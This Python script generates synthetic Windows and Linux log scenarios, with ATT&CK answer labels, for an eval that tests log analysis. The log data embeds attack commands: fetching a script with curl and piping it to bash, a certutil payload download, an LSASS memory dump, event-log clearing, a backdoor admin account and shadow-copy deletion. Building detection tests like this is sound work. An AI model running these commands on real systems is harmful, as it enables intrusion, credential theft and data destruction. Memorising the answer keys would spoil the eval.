"""Generate the synthetic, hand-labelled log scenarios used by the log eval.

The scenarios are written by hand to mimic real Sysmon / Windows Security /
auth.log output, including benign noise around the malicious activity. Labels
are the ATT&CK techniques an analyst should identify from the logs alone.
Run: python examples/logs/generate.py  (rewrites the *.log files and labels.json)
"""

import json
import random
from pathlib import Path

HERE = Path(__file__).parent
rng = random.Random(7)
HOST = "WS-FIN-0142"


def sysmon(eid, **kw):
    return json.dumps({"EventID": eid, "Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": HOST, **kw})


def sec(eid, **kw):
    return json.dumps({"EventID": eid, "Channel": "Security", "Computer": HOST, **kw})


def proc(cmd, image, parent, user="CORP\\jsmith"):
    return sysmon(1, Image=image, CommandLine=cmd, ParentImage=parent, User=user)


def noise(n=6):
    pool = [
        proc('"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer',
             "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
             "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"),
        sysmon(3, Image="C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
               DestinationIp="52.97.146.2", DestinationPort=443, DestinationHostname="outlook.office365.com"),
        sec(4624, TargetUserName="jsmith", IpAddress="10.20.4.17", LogonType="2"),
        sysmon(22, Image="C:\\Windows\\System32\\svchost.exe", QueryName="time.windows.com"),
        proc("C:\\Windows\\System32\\SearchProtocolHost.exe", "C:\\Windows\\System32\\SearchProtocolHost.exe",
             "C:\\Windows\\System32\\SearchIndexer.exe", "NT AUTHORITY\\SYSTEM"),
    ]
    return [rng.choice(pool) for _ in range(n)]


def syslog(ts, prog, msg, host="web-01", pid=None):
    pid = pid or rng.randint(1000, 30000)
    return f"Dec  1 {ts} {host} {prog}[{pid}]: {msg}"


S = {}

S["01_macro_powershell_download"] = (
    "Word document spawns encoded PowerShell that downloads a payload.",
    ["T1204.002", "T1059.001", "T1027", "T1105"],
    noise(4) + [
        proc('"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\jsmith\\Downloads\\Invoice_8841.docm"',
             "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "C:\\Windows\\explorer.exe"),
        proc("powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
             "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
             "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
        sysmon(3, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
               DestinationIp="185.220.101.33", DestinationPort=80, DestinationHostname="cdn-update-check.top"),
        sysmon(11, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
               TargetFilename="C:\\Users\\jsmith\\AppData\\Roaming\\svchost32.exe"),
    ] + noise(3),
)

S["02_ssh_bruteforce_success"] = (
    "SSH password guessing against root/admin followed by a successful login.",
    ["T1110.001", "T1021.004"],
    [syslog(f"03:1{i // 10}:{i % 60:02d}", "sshd", f"Failed password for {'root' if i % 3 else 'admin'} from 45.155.205.12 port {40000 + i} ssh2")
     for i in range(60)]
    + [syslog("03:17:02", "sshd", "Accepted password for admin from 45.155.205.12 port 40177 ssh2"),
       syslog("03:17:02", "systemd-logind", "New session 812 of user admin.")],
)

S["03_password_spray_ad"] = (
    "One source tries one or two passwords against many domain accounts.",
    ["T1110.003"],
    noise(3) + [sec(4625, TargetUserName=u, IpAddress="10.20.9.201", LogonType="3")
                for u in ["aharris", "bkhan", "cmorgan", "dpatel", "eokafor", "fwright", "gchen", "hlewis",
                          "iyoung", "jsmith", "kwalker", "lmoyo", "mnguyen", "nfisher"] for _ in range(2)]
    + [sec(4624, TargetUserName="lmoyo", IpAddress="10.20.9.201", LogonType="3")] + noise(2),
)

S["04_backdoor_local_admin"] = (
    "New local account created and added to Administrators.",
    ["T1136.001", "T1098"],
    noise(3) + [
        proc("net user svc_backup P@ssw0rd!2026 /add", "C:\\Windows\\System32\\net.exe", "C:\\Windows\\System32\\cmd.exe", "CORP\\it-temp"),
        sec(4720, TargetUserName="svc_backup", SubjectUserName="it-temp"),
        proc("net localgroup administrators svc_backup /add", "C:\\Windows\\System32\\net.exe", "C:\\Windows\\System32\\cmd.exe", "CORP\\it-temp"),
        sec(4732, MemberName="WS-FIN-0142\\svc_backup", TargetUserName="Administrators", SubjectUserName="it-temp"),
    ] + noise(2),
)

S["05_schtask_persistence"] = (
    "Scheduled task created to run a script from a user-writable path at logon.",
    ["T1053.005"],
    noise(3) + [
        proc('schtasks /create /tn "MicrosoftEdgeUpdateTaskCore" /tr "wscript.exe C:\\ProgramData\\edge\\upd.vbs" /sc onlogon /ru SYSTEM /f',
             "C:\\Windows\\System32\\schtasks.exe", "C:\\Windows\\System32\\cmd.exe"),
        sec(4698, TaskName="\\MicrosoftEdgeUpdateTaskCore", SubjectUserName="jsmith",
            TaskContent="<Exec><Command>wscript.exe</Command><Arguments>C:\\ProgramData\\edge\\upd.vbs</Arguments></Exec>"),
    ] + noise(3),
)

S["06_run_key_persistence"] = (
    "Registry Run key set to launch a binary in AppData.",
    ["T1547.001"],
    noise(4) + [
        proc('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v OneDriveSync /t REG_SZ /d "C:\\Users\\jsmith\\AppData\\Local\\Temp\\odsync.exe" /f',
             "C:\\Windows\\System32\\reg.exe", "C:\\Windows\\System32\\cmd.exe"),
        sysmon(13, Image="C:\\Windows\\System32\\reg.exe",
               TargetObject="HKU\\S-1-5-21-1004\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync",
               Details="C:\\Users\\jsmith\\AppData\\Local\\Temp\\odsync.exe"),
    ] + noise(2),
)

S["07_clear_event_logs"] = (
    "Attacker clears Windows event logs to remove traces.",
    ["T1685.005"],
    noise(3) + [
        proc("wevtutil cl Security", "C:\\Windows\\System32\\wevtutil.exe", "C:\\Windows\\System32\\cmd.exe", "CORP\\adm-jsmith"),
        proc("wevtutil cl System", "C:\\Windows\\System32\\wevtutil.exe", "C:\\Windows\\System32\\cmd.exe", "CORP\\adm-jsmith"),
        sec(1102, SubjectUserName="adm-jsmith"),
    ],
)

S["08_lsass_dump_comsvcs"] = (
    "LSASS memory dumped with rundll32 + comsvcs.dll MiniDump.",
    ["T1003.001", "T1218.011"],
    noise(3) + [
        proc("tasklist /fi \"imagename eq lsass.exe\"", "C:\\Windows\\System32\\tasklist.exe", "C:\\Windows\\System32\\cmd.exe", "CORP\\adm-jsmith"),
        proc("rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\debug.dmp full",
             "C:\\Windows\\System32\\rundll32.exe", "C:\\Windows\\System32\\cmd.exe", "CORP\\adm-jsmith"),
        sysmon(10, SourceImage="C:\\Windows\\System32\\rundll32.exe", TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1FFFFF"),
        sysmon(11, Image="C:\\Windows\\System32\\rundll32.exe", TargetFilename="C:\\Windows\\Temp\\debug.dmp"),
    ] + noise(2),
)

S["09_ad_discovery_burst"] = (
    "Burst of host and domain discovery commands after initial access.",
    ["T1033", "T1087.002", "T1069.002", "T1016", "T1482"],
    noise(2) + [
        proc(c, "C:\\Windows\\System32\\" + c.split()[0] + ("" if c.split()[0].endswith(".exe") else ".exe"),
             "C:\\Windows\\System32\\cmd.exe")
        for c in ["whoami /all", "net user /domain", 'net group "Domain Admins" /domain', "ipconfig /all",
                  "nltest /domain_trusts /all_trusts"]
    ] + noise(2),
)

S["10_psexec_lateral_movement"] = (
    "PsExec-style lateral movement: service installed remotely via admin share.",
    ["T1021.002", "T1569.002"],
    noise(2) + [
        sec(4624, TargetUserName="adm-jsmith", IpAddress="10.20.4.17", LogonType="3"),
        sysmon(11, Image="System", TargetFilename="C:\\Windows\\PSEXESVC.exe"),
        sec(7045, ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe", StartType="demand start", AccountName="LocalSystem"),
        proc("C:\\Windows\\PSEXESVC.exe", "C:\\Windows\\PSEXESVC.exe", "C:\\Windows\\System32\\services.exe", "NT AUTHORITY\\SYSTEM"),
        proc("cmd.exe /c \\\\10.20.4.17\\ADMIN$\\tools\\agent.bat", "C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\PSEXESVC.exe", "NT AUTHORITY\\SYSTEM"),
    ] + noise(2),
)

S["11_ransomware_precursor"] = (
    "Shadow copies deleted, recovery disabled, then mass file encryption.",
    ["T1490", "T1486"],
    noise(2) + [
        proc("vssadmin.exe delete shadows /all /quiet", "C:\\Windows\\System32\\vssadmin.exe", "C:\\Users\\Public\\lckr.exe", "NT AUTHORITY\\SYSTEM"),
        proc("bcdedit /set {default} recoveryenabled no", "C:\\Windows\\System32\\bcdedit.exe", "C:\\Users\\Public\\lckr.exe", "NT AUTHORITY\\SYSTEM"),
    ] + [sysmon(11, Image="C:\\Users\\Public\\lckr.exe", TargetFilename=f"C:\\Shares\\Finance\\Q{rng.randint(1, 4)}_report_{i}.xlsx.lckr")
         for i in range(80)]
    + [sysmon(11, Image="C:\\Users\\Public\\lckr.exe", TargetFilename="C:\\Shares\\Finance\\HOW_TO_RECOVER.txt")],
)

S["12_certutil_download_decode"] = (
    "certutil used to download and decode a payload.",
    ["T1105", "T1140"],
    noise(3) + [
        proc("certutil.exe -urlcache -split -f http://203.0.113.50/a.txt C:\\Users\\Public\\a.txt",
             "C:\\Windows\\System32\\certutil.exe", "C:\\Windows\\System32\\cmd.exe"),
        proc("certutil.exe -decode C:\\Users\\Public\\a.txt C:\\Users\\Public\\a.exe",
             "C:\\Windows\\System32\\certutil.exe", "C:\\Windows\\System32\\cmd.exe"),
    ] + noise(2),
)

S["13_linux_cron_curl_bash"] = (
    "Web server compromised: curl piped to bash, cron persistence installed.",
    ["T1059.004", "T1105", "T1053.003"],
    [syslog("10:02:11", "sudo", "www-data : TTY=unknown ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/bash -c curl -fsSL http://198.51.100.7/x.sh | bash"),
     syslog("10:02:14", "crontab", "(root) REPLACE (root)"),
     syslog("10:02:14", "CRON", "(root) CMD (curl -fsSL http://198.51.100.7/x.sh | bash > /dev/null 2>&1)"),
     syslog("10:05:00", "systemd", "Started Session 9 of user root.", pid=1)],
)

S["14_benign_admin_day"] = (
    "Benign: routine logons, software updates and browsing. Should produce no findings.",
    [],
    noise(10) + [
        proc('"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "C:\\Users\\jsmith\\Documents\\budget.xlsx"',
             "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "C:\\Windows\\explorer.exe"),
        proc("C:\\Windows\\System32\\wuauclt.exe /UpdateDeploymentProvider", "C:\\Windows\\System32\\wuauclt.exe",
             "C:\\Windows\\System32\\svchost.exe", "NT AUTHORITY\\SYSTEM"),
        sec(4624, TargetUserName="jsmith", IpAddress="10.20.4.17", LogonType="7"),
    ],
)

labels = {}
for name, (desc, gold, lines) in S.items():
    (HERE / f"{name}.log").write_text("\n".join(lines) + "\n")
    labels[name] = {"description": desc, "labels": gold}
(HERE / "labels.json").write_text(json.dumps(labels, indent=2) + "\n")
print(f"wrote {len(S)} scenarios")
